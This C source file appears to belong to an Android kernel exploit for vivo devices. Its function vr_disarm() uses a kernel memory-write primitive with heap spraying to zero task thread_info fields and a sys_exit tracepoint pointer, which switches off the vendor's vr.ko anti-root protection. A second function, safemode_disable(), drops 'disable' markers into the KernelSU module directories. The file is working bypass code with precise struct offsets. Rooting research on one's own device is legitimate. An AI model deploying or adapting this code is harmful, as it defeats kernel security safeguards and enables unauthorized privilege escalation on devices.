/*
 * vivo vr.ko anti-root bypass.
 *
 * Identical to timer-native's defeat_vr(), which is proven on this device.
 * vr.ko tags every shell/app-origin task in thread_info and reaps it from a
 * __tracepoint_sys_exit callback.  Three 8-byte zero stores neutralise it:
 *
 *   task + 0x00                  thread_info.flags (0x400 work bit + tag A)
 *   task + 0x28                  thread_info cpu slot; tag B lives at +0x2c
 *   __tracepoint_sys_exit + 0x40 tracepoint.funcs -> NULL
 *
 * thread_info is 48 bytes on all three kernels (BTF), so both task stores stay
 * inside it and leave __state at +0x30 untouched.  The tracepoint store is
 * global: it disables vr's sys_exit kill path for every task, including the
 * KernelSU helpers spawned later.
 */
#include "wacom.h"

int vr_disarm(unsigned long long task, unsigned long long slide, int spray)
{
    if (!is_kernel_ptr(task)) {
        wlog("[!] vr: bad task %#llx, disarm skipped\n", task);
        return -1;
    }
    if (!slide) {
        wlog("[!] vr: no slide; sys_exit kill path left intact\n");
        return -1;
    }
    wlog("[+] vr: de-tag task=%#llx (flags -> tagB -> tp)\n", task);
    /* The tracepoint store is what disables vr's sys_exit kill path globally.
     * Do it first so a miss on the task stores cannot leave the child exposed. */
    (void)write_store_retry(SYM_TP_SYS_EXIT + slide + TP_FUNCS, 1, spray, "vr.tp");
    (void)write_store_retry(task + TI_FLAGS, 1, spray, "vr.flags");
    (void)write_store_retry(task + TI_CPU, 1, spray, "vr.tagB");
    wlog("[+] vr: de-tag done (tags A+B cleared, sys_exit kill disabled)\n");
    return 0;
}

/*
 * Safemode, exactly as timer-native implements it: the rooted child creates a
 * `disable` marker in every module directory before ksud late-loads.
 */
void safemode_disable(void)
{
    DIR *md = opendir("/data/adb/modules");
    int n = 0;

    if (!md) {
        wlog("[safemode] cannot open /data/adb/modules: errno=%d\n", errno);
        return;
    }
    wlog("[safemode] disabling modules under /data/adb/modules\n");
    for (;;) {
        struct dirent *e = readdir(md);
        char path[512];
        int fd;

        if (!e)
            break;
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, ".."))
            continue;
        snprintf(path, sizeof(path), "/data/adb/modules/%s/disable", e->d_name);
        fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (fd < 0)
            wlog("[safemode] cannot disable %s: errno=%d\n", e->d_name, errno);
        else {
            close(fd);
            n++;
        }
    }
    closedir(md);
    wlog("[safemode] disabled %d module(s)\n", n);
}
